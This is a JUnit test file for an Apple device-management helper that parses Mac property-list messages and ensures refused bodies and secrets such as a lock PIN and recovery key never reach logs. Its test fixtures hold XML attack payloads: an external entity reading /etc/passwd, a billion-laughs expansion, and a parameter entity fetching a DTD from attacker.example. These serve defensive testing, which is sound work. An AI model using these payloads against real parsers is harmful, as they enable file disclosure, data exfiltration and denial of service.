package com.korur.oba.connect.apple.helper;

// 2. Third-party
import com.dd.plist.NSArray;
import com.dd.plist.NSData;
import com.dd.plist.NSDictionary;
import com.dd.plist.NSNumber;
import com.dd.plist.NSString;
import com.dd.plist.PropertyListParser;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Nested;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.ExtendWith;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.Arguments;
import org.junit.jupiter.params.provider.MethodSource;
import org.mockito.ArgumentCaptor;
import org.mockito.Mock;
import org.mockito.junit.jupiter.MockitoExtension;

import static org.assertj.core.api.Assertions.assertThat;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.ArgumentMatchers.eq;
import static org.mockito.Mockito.atLeastOnce;
import static org.mockito.Mockito.verify;

// 3. Java SDK
import java.net.URI;
import java.nio.charset.StandardCharsets;
import java.util.Base64;
import java.util.List;
import java.util.Optional;
import java.util.UUID;

// 4. Internal
import com.korur.oba.connect.apple.constant.validator.AppleMdmRequestValidatorLogConstant;
import com.korur.oba.connect.apple.exception.ExceptionDomainAppleError;
import com.korur.oba.connect.apple.fixture.UlakMdmPlistTestData;
import com.korur.oba.connect.apple.properties.ApplePlatformSettings;
import com.korur.oba.connect.apple.service.AppleConnectionQueryService;
import com.korur.oba.connect.apple.validator.AppleMdmRequestValidator;
import com.korur.oba.dojo.exception.internal.business.BadRequestException;
import com.korur.oba.dojo.logging.enums.LogLayer;
import com.korur.oba.dojo.logging.enums.LogPrefix;
import com.korur.oba.dojo.logging.service.LoggingService;
import com.korur.oba.shrine.device.dto.DeviceCheckInMessage;
import com.korur.oba.shrine.device.dto.DeviceCommandDelivery;
import com.korur.oba.shrine.device.dto.DeviceConnectMessage;
import com.korur.oba.shrine.device.dto.DeviceInformationReport;
import com.korur.oba.shrine.device.dto.DeviceInstalledAppReport;
import com.korur.oba.shrine.device.dto.DeviceSecurityReport;
import com.korur.oba.shrine.device.dto.DeviceErrorChainEntry;
import com.korur.oba.shrine.device.enums.DeviceCommandRequestType;
import com.korur.oba.shrine.device.enums.DeviceConnectStatus;
import com.korur.oba.shrine.device.enums.DeviceCheckInMessageType;

/**
 * Unit tests of reading a Mac's property list message.
 *
 * @docType TEST
 * @author Merthan Tukus
 * @since 2026-12-20
 * @updated 2026-12-20
 */
@ExtendWith(MockitoExtension.class)
@DisplayName("Reading a Mac's property list message")
class AppleMdmPlistHelperUnitTest {

    private static final String SECRET_MARKER = "secret-marker-7f3a";
    private static final String PLIST_START = "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n";
    private static final String APPLE_DOCTYPE = "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
            + "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n";

    @Mock
    private AppleConnectionQueryService appleConnectionQueryService;

    @Mock
    private LoggingService loggingService;

    private AppleMdmPlistHelper helper;

    @BeforeEach
    void setUp() {
        AppleMdmRequestValidator validator = new AppleMdmRequestValidator(
                new ApplePlatformSettings(null, null, URI.create("https://mdm.example.com")),
                appleConnectionQueryService, loggingService);
        helper = new AppleMdmPlistHelper(validator, loggingService);
    }

    /** Bodies that must be refused, each with the check it fails. */
    static List<Arguments> refusedBodies() {
        String entityBody = PLIST_START
                + "<!DOCTYPE plist [<!ENTITY secret SYSTEM \"file:///etc/passwd\">]>\n"
                + "<plist version=\"1.0\"><dict><key>MessageType</key><string>&secret;</string></dict></plist>";
        String billionLaughs = PLIST_START
                + "<!DOCTYPE plist [<!ENTITY a \"aaaaaaaaaa\"><!ENTITY b \"&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;\">]>\n"
                + "<plist version=\"1.0\"><dict><key>MessageType</key><string>&b;</string></dict></plist>";
        String parameterEntity = PLIST_START
                + "<!DOCTYPE plist [<!ENTITY % remote SYSTEM \"http://attacker.example/x.dtd\"> %remote;]>\n"
                + "<plist version=\"1.0\"><dict/></plist>";
        StringBuilder deep = new StringBuilder(PLIST_START + "<plist version=\"1.0\"><dict><key>k</key>");
        for (int level = 0; level < 40; level++) {
            deep.append("<array>");
        }
        for (int level = 0; level < 40; level++) {
            deep.append("</array>");
        }
        deep.append("</dict></plist>");
        return List.of(
                Arguments.of("binary plist", "bplist00" + SECRET_MARKER,
                        AppleMdmRequestValidatorLogConstant.REASON_BINARY_PLIST),
                Arguments.of("not XML", "MessageType=" + SECRET_MARKER,
                        AppleMdmRequestValidatorLogConstant.REASON_MALFORMED_XML),
                Arguments.of("unclosed element", PLIST_START + "<plist><dict><key>" + SECRET_MARKER,
                        AppleMdmRequestValidatorLogConstant.REASON_MALFORMED_XML),
                Arguments.of("external entity", entityBody,
                        AppleMdmRequestValidatorLogConstant.REASON_ENTITY_DECLARATIONS),
                Arguments.of("entity expansion", billionLaughs,
                        AppleMdmRequestValidatorLogConstant.REASON_ENTITY_DECLARATIONS),
                Arguments.of("external parameter entity", parameterEntity,
                        AppleMdmRequestValidatorLogConstant.REASON_ENTITY_DECLARATIONS),
                Arguments.of("too deep", deep.toString(), AppleMdmRequestValidatorLogConstant.REASON_TOO_DEEP),
                Arguments.of("array at the top", PLIST_START + APPLE_DOCTYPE
                        + "<plist version=\"1.0\"><array><string>" + SECRET_MARKER + "</string></array></plist>",
                        AppleMdmRequestValidatorLogConstant.REASON_NOT_A_DICTIONARY),
                Arguments.of("integer that is not a number", PLIST_START + "<plist version=\"1.0\"><dict><key>k</key>"
                        + "<integer>" + SECRET_MARKER + "</integer></dict></plist>",
                        AppleMdmRequestValidatorLogConstant.REASON_NOT_A_DICTIONARY));
    }

    @Nested
    @DisplayName("readMessage")
    class ReadMessage {

        @Test
        @DisplayName("A message as a Mac writes it, with Apple's document type line, is read as a dictionary")
        void appleMessage_returnsDictionary() {
            // Arrange
            byte[] body = UlakMdmPlistTestData.body(UlakMdmPlistTestData.message("Authenticate",
                    "SerialNumber", "C02TEST", "UDID", "0000-1111"));

            // Act
            NSDictionary message = helper.readMessage(body);

            // Assert
            assertEquals(new NSString("Authenticate"), message.objectForKey("MessageType"));
            assertEquals(new NSString("C02TEST"), message.objectForKey("SerialNumber"));
            assertThat(new String(body, StandardCharsets.UTF_8)).contains("<!DOCTYPE plist PUBLIC");
        }

        @Test
        @DisplayName("A message without a document type line is read too")
        void messageWithoutDoctype_returnsDictionary() {
            // Arrange
            byte[] body = (PLIST_START + "<plist version=\"1.0\"><dict><key>MessageType</key>"
                    + "<string>CheckOut</string></dict></plist>").getBytes(StandardCharsets.UTF_8);

            // Act
            NSDictionary message = helper.readMessage(body);

            // Assert
            assertEquals(new NSString("CheckOut"), message.objectForKey("MessageType"));
        }

        @ParameterizedTest(name = "{0}")
        @MethodSource("com.korur.oba.connect.apple.helper.AppleMdmPlistHelperUnitTest#refusedBodies")
        @DisplayName("A body that fails a reading check is refused with 400, and the log names the check, never the body")
        void refusedBody_throwsBadRequestWithoutLoggingBody(String scenario, String body, String reason) {
            // Act
            BadRequestException refusal = assertThrows(BadRequestException.class,
                    () -> helper.readMessage(body.getBytes(StandardCharsets.UTF_8)), scenario);

            // Assert
            assertEquals(ExceptionDomainAppleError.API_APPLE_MDM_MESSAGE_UNREADABLE.getCode(), refusal.getErrorCode());
            verify(loggingService).info(any(LogPrefix.class), eq(LogLayer.VALIDATOR),
                    eq(AppleMdmRequestValidatorLogConstant.MESSAGE_REFUSED), eq(reason));
            ArgumentCaptor<Object> logArguments = ArgumentCaptor.forClass(Object.class);
            verify(loggingService, atLeastOnce()).info(any(LogPrefix.class), any(LogLayer.class), anyString(),
                    logArguments.capture());
            List<Object> logged = logArguments.getAllValues();
            assertThat(logged.toString()).doesNotContain(SECRET_MARKER).doesNotContain("passwd");
        }
    }

    /** Check-in messages that must be refused, each with the check it fails. */
    static List<Arguments> refusedCheckIns() {
        return List.of(
                Arguments.of(UlakMdmPlistTestData.message("SetBootstrapToken"),
                        AppleMdmRequestValidatorLogConstant.REASON_UNSUPPORTED_TYPE),
                Arguments.of(UlakMdmPlistTestData.message("DeclarativeManagement", "Endpoint", "status"),
                        AppleMdmRequestValidatorLogConstant.REASON_UNSUPPORTED_ENDPOINT),
                Arguments.of(UlakMdmPlistTestData.message("DeclarativeManagement", "Endpoint", "status",
                        "Data", "not-data"), AppleMdmRequestValidatorLogConstant.REASON_BAD_VALUE),
                Arguments.of(UlakMdmPlistTestData.message("Authenticate", "Topic", "topic", "SerialNumber", "C02"),
                        AppleMdmRequestValidatorLogConstant.REASON_MISSING_KEY),
                Arguments.of(UlakMdmPlistTestData.message("TokenUpdate", "Topic", "topic", "PushMagic", "magic"),
                        AppleMdmRequestValidatorLogConstant.REASON_MISSING_KEY),
                Arguments.of(UlakMdmPlistTestData.message("TokenUpdate", "Topic", "topic", "PushMagic", "magic",
                        "Token", "not-data"), AppleMdmRequestValidatorLogConstant.REASON_BAD_VALUE),
                Arguments.of(UlakMdmPlistTestData.message("Authenticate", "Topic", "topic", "SerialNumber",
                        "C".repeat(65), "UDID", "udid"), AppleMdmRequestValidatorLogConstant.REASON_BAD_VALUE),
                Arguments.of(UlakMdmPlistTestData.message("DeclarativeManagement", "UDID", "udid", "Endpoint",
                        "declaration/configuration/" + "d".repeat(487)),
                        AppleMdmRequestValidatorLogConstant.REASON_BAD_VALUE));
    }

    @Nested
    @DisplayName("readCheckIn")
    class ReadCheckIn {

        @Test
        @DisplayName("A TokenUpdate is read with its token as lowercase hex and a user key flagged")
        void tokenUpdate_returnsMessage() {
            // Arrange
            byte[] body = UlakMdmPlistTestData.body(UlakMdmPlistTestData.message("TokenUpdate", "Topic", "topic",
                    "Token", new NSData(new byte[] {(byte) 0xAB, 0x01}), "PushMagic", "magic",
                    "AwaitingConfiguration", new NSNumber(true), "UserShortName", "ada"));

            // Act
            DeviceCheckInMessage message = helper.readCheckIn(body);

            // Assert
            assertEquals(DeviceCheckInMessageType.TOKEN_UPDATE, message.messageType());
            assertEquals("ab01", message.pushToken());
            assertEquals("magic", message.pushMagic());
            assertTrue(message.awaitingConfiguration());
            assertTrue(message.userChannel());
        }

        @Test
        @DisplayName("An Authenticate is read with what the Mac reports about itself")
        void authenticate_returnsMessage() {
            // Arrange
            byte[] body = UlakMdmPlistTestData.body(UlakMdmPlistTestData.message("Authenticate", "Topic", "topic",
                    "SerialNumber", "C02TEST", "UDID", "udid", "OSVersion", "15.2", "DeviceName", "Mac"));

            // Act
            DeviceCheckInMessage message = helper.readCheckIn(body);

            // Assert
            assertEquals(DeviceCheckInMessageType.AUTHENTICATE, message.messageType());
            assertEquals("C02TEST", message.serialNumber());
            assertEquals("15.2", message.osVersion());
            assertFalse(message.userChannel());
        }

        @Test
        @DisplayName("A DeclarativeManagement is read with the endpoint the Mac asks for")
        void declarativeManagement_returnsEndpoint() {
            // Arrange
            byte[] body = UlakMdmPlistTestData.body(UlakMdmPlistTestData.message("DeclarativeManagement",
                    "UDID", "udid", "Endpoint", "declaration-items"));

            // Act
            DeviceCheckInMessage message = helper.readCheckIn(body);

            // Assert
            assertEquals(DeviceCheckInMessageType.DECLARATIVE_MANAGEMENT, message.messageType());
            assertEquals("declaration-items", message.endpoint());
        }

        @Test
        @DisplayName("A declaration endpoint is read in full when its identifier fills the 255 character column")
        void declarationEndpointOfLongestIdentifier_returnsEndpoint() {
            // Arrange
            String endpoint = "declaration/configuration/" + "d".repeat(255);
            byte[] body = UlakMdmPlistTestData.body(UlakMdmPlistTestData.message("DeclarativeManagement",
                    "UDID", "udid", "Endpoint", endpoint));

            // Act
            DeviceCheckInMessage message = helper.readCheckIn(body);

            // Assert
            assertEquals(endpoint, message.endpoint());
        }

        @Test
        @DisplayName("A DeclarativeManagement to the status endpoint is read with its report as text")
        void statusReport_returnsReportText() {
            // Arrange
            String report = "{\"StatusItems\":{}}";
            byte[] body = UlakMdmPlistTestData.body(UlakMdmPlistTestData.message("DeclarativeManagement",
                    "Endpoint", "status", "Data", new NSData(report.getBytes(StandardCharsets.UTF_8))));

            // Act
            DeviceCheckInMessage message = helper.readCheckIn(body);

            // Assert
            assertEquals("status", message.endpoint());
            assertEquals(report, message.statusReport());
        }

        @ParameterizedTest(name = "{1}")
        @MethodSource("com.korur.oba.connect.apple.helper.AppleMdmPlistHelperUnitTest#refusedCheckIns")
        @DisplayName("A message Ulak does not handle, or with a missing or bad value, is refused with 400")
        void refusedCheckIn_throwsBadRequest(NSDictionary message, String reason) {
            // Act
            BadRequestException refusal = assertThrows(BadRequestException.class,
                    () -> helper.readCheckIn(UlakMdmPlistTestData.body(message)));

            // Assert
            assertEquals(ExceptionDomainAppleError.API_APPLE_MDM_MESSAGE_UNREADABLE.getCode(), refusal.getErrorCode());
            verify(loggingService).info(any(LogPrefix.class), eq(LogLayer.VALIDATOR),
                    eq(AppleMdmRequestValidatorLogConstant.MESSAGE_REFUSED), eq(reason));
        }
    }

    /** A connect message with the given Status and key and value pairs after it. */
    private static byte[] connectBody(String status, Object... keysAndValues) {
        NSDictionary message = new NSDictionary();
        message.put("Status", status);
        message.put("UDID", "udid-of-the-test-mac");
        // Keys and values come in pairs; an odd count is a mistake in the test, named here instead of as an index error.
        if (keysAndValues.length % 2 != 0) {
            throw new IllegalArgumentException("Keys and values must come in pairs, got " + keysAndValues.length);
        }
        for (int index = 0; index < keysAndValues.length; index += 2) {
            message.put((String) keysAndValues[index], keysAndValues[index + 1]);
        }
        return UlakMdmPlistTestData.body(message);
    }

    /** An ErrorChain of one entry, as a Mac reports a failed command. */
    private static NSArray errorChain() {
        NSDictionary entry = new NSDictionary();
        entry.put("ErrorCode", 12021);
        entry.put("ErrorDomain", "MCMDMErrorDomain");
        entry.put("USEnglishDescription", "The command could not be run.");
        NSArray chain = new NSArray(1);
        chain.setValue(0, entry);
        return chain;
    }

    @Nested
    @DisplayName("readConnect")
    class ReadConnect {

        @Test
        @DisplayName("An Idle is read without a command or result")
        void idle_returnsMessageWithoutCommand() {
            // Act
            DeviceConnectMessage message = helper.readConnect(connectBody("Idle"));

            // Assert
            assertEquals(DeviceConnectStatus.IDLE, message.status());
            assertNull(message.commandUuid());
            assertNull(message.resultPlist());
        }

        @Test
        @DisplayName("An Acknowledged keeps the whole body as its result")
        void acknowledged_keepsBodyAsResult() {
            // Arrange
            UUID commandUuid = UUID.randomUUID();
            byte[] body = connectBody("Acknowledged", "CommandUUID", commandUuid.toString(), "QueryResponses",
                    new NSDictionary());

            // Act
            DeviceConnectMessage message = helper.readConnect(body);

            // Assert
            assertEquals(DeviceConnectStatus.ACKNOWLEDGED, message.status());
            assertEquals(commandUuid, message.commandUuid());
            assertEquals(new String(body, StandardCharsets.UTF_8), message.resultPlist());
        }

        @Test
        @DisplayName("An Error keeps its ErrorChain and no result")
        void error_keepsErrorChain() {
            // Arrange
            byte[] body = connectBody("Error", "CommandUUID", UUID.randomUUID().toString(), "ErrorChain",
                    errorChain());

            // Act
            DeviceConnectMessage message = helper.readConnect(body);

            // Assert
            assertEquals(DeviceConnectStatus.ERROR, message.status());
            assertThat(message.errorChain()).contains("MCMDMErrorDomain");
            assertNull(message.resultPlist());
        }

        @Test
        @DisplayName("A CommandUUID that is no UUID names no command and is passed on as null")
        void commandUuidNotUuid_returnsNullCommand() {
            // Act
            DeviceConnectMessage message = helper.readConnect(connectBody("NotNow", "CommandUUID", "not-a-uuid"));

            // Assert
            assertEquals(DeviceConnectStatus.NOT_NOW, message.status());
            assertNull(message.commandUuid());
        }

        @Test
        @DisplayName("A status Ulak does not handle is refused with 400")
        void unknownStatus_throwsBadRequest() {
            // Act
            BadRequestException refusal = assertThrows(BadRequestException.class,
                    () -> helper.readConnect(connectBody("Unknown")));

            // Assert
            assertEquals(ExceptionDomainAppleError.API_APPLE_MDM_MESSAGE_UNREADABLE.getCode(), refusal.getErrorCode());
        }

        @Test
        @DisplayName("An ErrorChain that is no array is refused with 400")
        void errorChainNotArray_throwsBadRequest() {
            // Arrange
            byte[] body = connectBody("Error", "CommandUUID", UUID.randomUUID().toString(), "ErrorChain", "text");

            // Act
            BadRequestException refusal = assertThrows(BadRequestException.class, () -> helper.readConnect(body));

            // Assert
            assertEquals(ExceptionDomainAppleError.API_APPLE_MDM_MESSAGE_UNREADABLE.getCode(), refusal.getErrorCode());
        }
    }

    @Nested
    @DisplayName("writeCommand")
    class WriteCommand {

        @Test
        @DisplayName("The command is the CommandUUID beside the stored Command dictionary")
        void storedCommand_wrapsWithCommandUuid() throws Exception {
            // Arrange
            UUID commandUuid = UUID.randomUUID();
            NSDictionary command = new NSDictionary();
            command.put("RequestType", "DeviceInformation");
            DeviceCommandDelivery delivery = new DeviceCommandDelivery(commandUuid,
                    DeviceCommandRequestType.DEVICE_INFORMATION, command.toXMLPropertyList(), null);

            // Act
            byte[] body = helper.writeCommand(delivery).orElseThrow();

            // Assert
            NSDictionary written = (NSDictionary) PropertyListParser.parse(body);
            assertEquals(commandUuid.toString(), written.objectForKey("CommandUUID").toJavaObject());
            NSDictionary writtenCommand = (NSDictionary) written.objectForKey("Command");
            assertEquals("DeviceInformation", writtenCommand.objectForKey("RequestType").toJavaObject());
        }

        @Test
        @DisplayName("A lock's PIN joins the Command dictionary in the body and never reaches a log line")
        void lockWithPin_addsPinToCommand() throws Exception {
            // Arrange
            NSDictionary command = new NSDictionary();
            command.put("RequestType", "DeviceLock");
            DeviceCommandDelivery delivery = new DeviceCommandDelivery(UUID.randomUUID(),
                    DeviceCommandRequestType.DEVICE_LOCK, command.toXMLPropertyList(), "482913");

            // Act
            byte[] body = helper.writeCommand(delivery).orElseThrow();

            // Assert
            NSDictionary written = (NSDictionary) PropertyListParser.parse(body);
            NSDictionary writtenCommand = (NSDictionary) written.objectForKey("Command");
            assertEquals("DeviceLock", writtenCommand.objectForKey("RequestType").toJavaObject());
            assertEquals("482913", writtenCommand.objectForKey("PIN").toJavaObject());
            ArgumentCaptor<Object> logArguments = ArgumentCaptor.forClass(Object.class);
            verify(loggingService, atLeastOnce()).observe(any(LogPrefix.class), any(LogLayer.class), anyString(),
                    logArguments.capture());
            assertThat(logArguments.getAllValues().toString()).doesNotContain("482913");
        }

        @Test
        @DisplayName("A stored payload that is no dictionary gives no body and is never logged")
        void unreadablePayload_returnsEmpty() {
            // Arrange
            DeviceCommandDelivery delivery = new DeviceCommandDelivery(UUID.randomUUID(),
                    DeviceCommandRequestType.DEVICE_LOCK, "not a plist " + SECRET_MARKER, null);

            // Act
            Optional<byte[]> body = helper.writeCommand(delivery);

            // Assert
            assertTrue(body.isEmpty());
            ArgumentCaptor<Object> logArguments = ArgumentCaptor.forClass(Object.class);
            verify(loggingService, atLeastOnce()).info(any(LogPrefix.class), any(LogLayer.class), anyString(),
                    logArguments.capture());
            assertThat(logArguments.getAllValues().toString()).doesNotContain(SECRET_MARKER);
        }
    }

    /** An acknowledged answer as the Mac sends it, with the answer's dictionary under its key. */
    private static String acknowledgedAnswer(String answerKey, NSDictionary answer) {
        NSDictionary message = new NSDictionary();
        message.put("Status", "Acknowledged");
        message.put("CommandUUID", UUID.randomUUID().toString());
        message.put("UDID", "UDID-OF-THE-TEST-MAC");
        message.put(answerKey, answer);
        return message.toXMLPropertyList();
    }

    @Nested
    @DisplayName("readDeviceInformation")
    class ReadDeviceInformation {

        @Test
        @DisplayName("The QueryResponses of a DeviceInformation answer become the report")
        void queryResponses_returnsReport() {
            // Arrange
            NSDictionary responses = new NSDictionary();
            responses.put("SerialNumber", "C02TESTSERIAL");
            responses.put("UDID", "UDID-OF-THE-TEST-MAC");
            responses.put("Model", "Mac14,2");
            responses.put("OSVersion", "15.2");
            responses.put("BuildVersion", "24C101");
            responses.put("DeviceName", "Test Mac");
            String answer = acknowledgedAnswer("QueryResponses", responses);

            // Act
            DeviceInformationReport report = helper.readDeviceInformation(answer);

            // Assert
            assertEquals(new DeviceInformationReport("C02TESTSERIAL", "UDID-OF-THE-TEST-MAC", "Mac14,2", "15.2",
                    "24C101", "Test Mac"), report);
        }

        @Test
        @DisplayName("A value of another type, or one left out, is passed on as null instead of refusing the answer")
        void wrongTypeOrMissing_returnsNullValues() {
            // Arrange
            NSDictionary responses = new NSDictionary();
            responses.put("Model", new NSNumber(42));
            responses.put("OSVersion", "15.2");
            String answer = acknowledgedAnswer("QueryResponses", responses);

            // Act
            DeviceInformationReport report = helper.readDeviceInformation(answer);

            // Assert
            assertNull(report.model());
            assertNull(report.serialNumber());
            assertEquals("15.2", report.osVersion());
        }

        @Test
        @DisplayName("An answer without QueryResponses gives a report of null values")
        void noQueryResponses_returnsEmptyReport() {
            // Arrange
            String answer = acknowledgedAnswer("Other", new NSDictionary());

            // Act
            DeviceInformationReport report = helper.readDeviceInformation(answer);

            // Assert
            assertEquals(new DeviceInformationReport(null, null, null, null, null, null), report);
        }
    }

    @Nested
    @DisplayName("readSecurityInfo")
    class ReadSecurityInfo {

        @Test
        @DisplayName("Flags, numbers and texts are read by their dotted path and the recovery key travels apart")
        void securityInfo_returnsFlattenedFieldsAndKey() {
            // Arrange
            byte[] recoveryKey = ("recovery-envelope-" + SECRET_MARKER).getBytes(StandardCharsets.UTF_8);
            NSDictionary firewall = new NSDictionary();
            firewall.put("FirewallEnabled", true);
            firewall.put("Applications", new NSArray(new NSString("com.example.app")));
            NSDictionary securityInfo = new NSDictionary();
            securityInfo.put("FDE_Enabled", true);
            securityInfo.put("SystemIntegrityProtectionEnabled", false);
            securityInfo.put("AutoLockTime", 300);
            securityInfo.put("FirewallSettings", firewall);
            securityInfo.put("FDE_PersonalRecoveryKeyCMS", new NSData(recoveryKey));
            NSDictionary secureBoot = new NSDictionary();
            secureBoot.put("SecureBootLevel", "full");
            securityInfo.put("SecureBoot", secureBoot);
            String answer = acknowledgedAnswer("SecurityInfo", securityInfo);

            // Act
            DeviceSecurityReport report = helper.readSecurityInfo(answer);

            // Assert
            assertEquals(Boolean.TRUE, report.fields().get("FDE_Enabled"));
            assertEquals(Boolean.FALSE, report.fields().get("SystemIntegrityProtectionEnabled"));
            assertEquals(Boolean.TRUE, report.fields().get("FirewallSettings.FirewallEnabled"));
            assertEquals(300L, report.fields().get("AutoLockTime"));
            assertEquals("full", report.fields().get("SecureBoot.SecureBootLevel"));
            assertFalse(report.fields().containsKey("FirewallSettings.Applications"));
            assertFalse(report.fields().containsKey("FDE_PersonalRecoveryKeyCMS"));
            assertEquals(Base64.getEncoder().encodeToString(recoveryKey), report.recoveryKeyCms());
        }

        @Test
        @DisplayName("A Mac without FileVault sends no recovery key")
        void noRecoveryKey_returnsNullKey() {
            // Arrange
            NSDictionary securityInfo = new NSDictionary();
            securityInfo.put("FDE_Enabled", false);
            String answer = acknowledgedAnswer("SecurityInfo", securityInfo);

            // Act
            DeviceSecurityReport report = helper.readSecurityInfo(answer);

            // Assert
            assertNull(report.recoveryKeyCms());
            assertEquals(Boolean.FALSE, report.fields().get("FDE_Enabled"));
        }

        @Test
        @DisplayName("An answer without SecurityInfo gives no fields")
        void noSecurityInfo_returnsNoFields() {
            // Arrange
            String answer = acknowledgedAnswer("Other", new NSDictionary());

            // Act
            DeviceSecurityReport report = helper.readSecurityInfo(answer);

            // Assert
            assertTrue(report.fields().isEmpty());
            assertNull(report.recoveryKeyCms());
        }
    }

    @Nested
    @DisplayName("readRotatedRecoveryKey")
    class ReadRotatedRecoveryKey {

        @Test
        @DisplayName("The new key of a RotateResult travels on as base64 CMS")
        void rotateResult_returnsTheNewKeyAsBase64() {
            // Arrange: the Mac returns its new key encrypted to the escrow certificate.
            byte[] encryptedKey = ("rotated-envelope-" + SECRET_MARKER).getBytes(StandardCharsets.UTF_8);
            NSDictionary rotateResult = new NSDictionary();
            rotateResult.put("EncryptedNewRecoveryKey", new NSData(encryptedKey));
            String answer = acknowledgedAnswer("RotateResult", rotateResult);

            // Act: read the answer.
            Optional<String> rotatedRecoveryKey = helper.readRotatedRecoveryKey(answer);

            // Assert: the envelope comes back unchanged as base64.
            assertEquals(Optional.of(Base64.getEncoder().encodeToString(encryptedKey)), rotatedRecoveryKey);
        }

        @Test
        @DisplayName("A RotateResult without data, with empty data or with another type gives no key")
        void unusableRotateResult_returnsNoKey() {
            // Arrange: three answers that carry no key the escrow can store.
            NSDictionary withoutKey = new NSDictionary();
            NSDictionary withEmptyKey = new NSDictionary();
            withEmptyKey.put("EncryptedNewRecoveryKey", new NSData(new byte[0]));
            NSDictionary withText = new NSDictionary();
            withText.put("EncryptedNewRecoveryKey", "not-data");

            // Act and Assert: none of them gives a key.
            assertEquals(Optional.empty(), helper.readRotatedRecoveryKey(acknowledgedAnswer("RotateResult", withoutKey)));
            assertEquals(Optional.empty(),
                    helper.readRotatedRecoveryKey(acknowledgedAnswer("RotateResult", withEmptyKey)));
            assertEquals(Optional.empty(), helper.readRotatedRecoveryKey(acknowledgedAnswer("RotateResult", withText)));
        }

        @Test
        @DisplayName("An answer without a RotateResult gives no key")
        void noRotateResult_returnsNoKey() {
            // Arrange: an acknowledgement that carries something else.
            String answer = acknowledgedAnswer("Other", new NSDictionary());

            // Act: read the answer.
            Optional<String> rotatedRecoveryKey = helper.readRotatedRecoveryKey(answer);

            // Assert: no key.
            assertTrue(rotatedRecoveryKey.isEmpty());
        }
    }

    @Nested
    @DisplayName("readErrorChain")
    class ReadErrorChain {

        @Test
        @DisplayName("A stored ErrorChain gives the domain and code of each entry, never its descriptions")
        void storedChain_returnsDomainAndCode() {
            // Arrange: a second entry without a code and a third that is no dictionary are skipped.
            NSDictionary withoutCode = new NSDictionary();
            withoutCode.put("ErrorDomain", "MDMClientError");
            NSDictionary second = new NSDictionary();
            second.put("ErrorCode", 4);
            second.put("ErrorDomain", "MDMClientError");
            second.put("USEnglishDescription", SECRET_MARKER);
            NSArray chain = new NSArray(errorChain().objectAtIndex(0), withoutCode, new NSString("loose"), second);
            String stored = chain.toXMLPropertyList();

            // Act
            List<DeviceErrorChainEntry> entries = helper.readErrorChain(stored);

            // Assert
            assertEquals(List.of(new DeviceErrorChainEntry("MCMDMErrorDomain", 12021L),
                    new DeviceErrorChainEntry("MDMClientError", 4L)), entries);
            assertThat(entries.toString()).doesNotContain(SECRET_MARKER);
        }

        @Test
        @DisplayName("A stored value that is no array or declares entities gives no entries")
        void unreadableChain_returnsEmpty() {
            // Arrange
            String dictionary = new NSDictionary().toXMLPropertyList();
            String entity = PLIST_START + "<!DOCTYPE plist [<!ENTITY a \"MCMDMErrorDomain\">]>\n"
                    + "<plist version=\"1.0\"><array><dict><key>ErrorDomain</key><string>&a;</string>"
                    + "<key>ErrorCode</key><integer>1</integer></dict></array></plist>";

            // Act and assert
            assertThat(helper.readErrorChain(dictionary)).isEmpty();
            assertThat(helper.readErrorChain(entity)).isEmpty();
            assertThat(helper.readErrorChain("not a property list")).isEmpty();
        }
    }

    /** One app entry of an InstalledApplicationList answer. */
    private static NSDictionary listedApp(String identifier, String name, String shortVersion, String version) {
        NSDictionary app = new NSDictionary();
        if (identifier != null) {
            app.put("Identifier", identifier);
        }
        if (name != null) {
            app.put("Name", name);
        }
        if (shortVersion != null) {
            app.put("ShortVersion", shortVersion);
        }
        if (version != null) {
            app.put("Version", version);
        }
        return app;
    }

    /** An acknowledged InstalledApplicationList answer with the given list. */
    private static String installedApplicationAnswer(NSArray apps) {
        NSDictionary message = new NSDictionary();
        message.put("Status", "Acknowledged");
        message.put("CommandUUID", UUID.randomUUID().toString());
        message.put("UDID", "UDID-OF-THE-TEST-MAC");
        message.put("InstalledApplicationList", apps);
        return message.toXMLPropertyList();
    }

    @Nested
    @DisplayName("readInstalledApplications")
    class ReadInstalledApplications {

        @Test
        @DisplayName("Each listed app keeps its identifier, name and ShortVersion, or Version without one")
        void listedApps_returnsReports() {
            // Arrange
            NSArray apps = new NSArray(
                    listedApp("com.apple.Safari", "Safari", "18.2", "20620.1.16"),
                    listedApp(null, "Legacy Tool", null, "7"));
            String answer = installedApplicationAnswer(apps);

            // Act
            List<DeviceInstalledAppReport> reports = helper.readInstalledApplications(answer);

            // Assert
            assertEquals(List.of(new DeviceInstalledAppReport("com.apple.Safari", "Safari", "18.2"),
                    new DeviceInstalledAppReport(null, "Legacy Tool", "7")), reports);
        }

        @Test
        @DisplayName("An entry without a name, or one that is not a dictionary, is left out")
        void unnamedOrMalformedEntry_isLeftOut() {
            // Arrange
            NSArray apps = new NSArray(
                    listedApp("com.example.unnamed", null, "1.0", null),
                    new NSString("not-an-app"),
                    listedApp("com.example.named", "Named", "2.0", null));
            String answer = installedApplicationAnswer(apps);

            // Act
            List<DeviceInstalledAppReport> reports = helper.readInstalledApplications(answer);

            // Assert
            assertEquals(List.of(new DeviceInstalledAppReport("com.example.named", "Named", "2.0")), reports);
        }

        @Test
        @DisplayName("An answer without a list gives no apps")
        void noList_returnsEmpty() {
            // Arrange
            String answer = acknowledgedAnswer("Other", new NSDictionary());

            // Act
            List<DeviceInstalledAppReport> reports = helper.readInstalledApplications(answer);

            // Assert
            assertTrue(reports.isEmpty());
        }
    }

    /** A listed profile with the given PayloadIdentifier, or without one when it is null. */
    private static NSDictionary listedProfile(String identifier) {
        NSDictionary profile = new NSDictionary();
        profile.put("PayloadDisplayName", "Listed profile");
        profile.put("PayloadUUID", UUID.randomUUID().toString());
        // A profile without an identifier leaves the key out, as a malformed answer would.
        if (identifier != null) {
            profile.put("PayloadIdentifier", identifier);
        }
        return profile;
    }

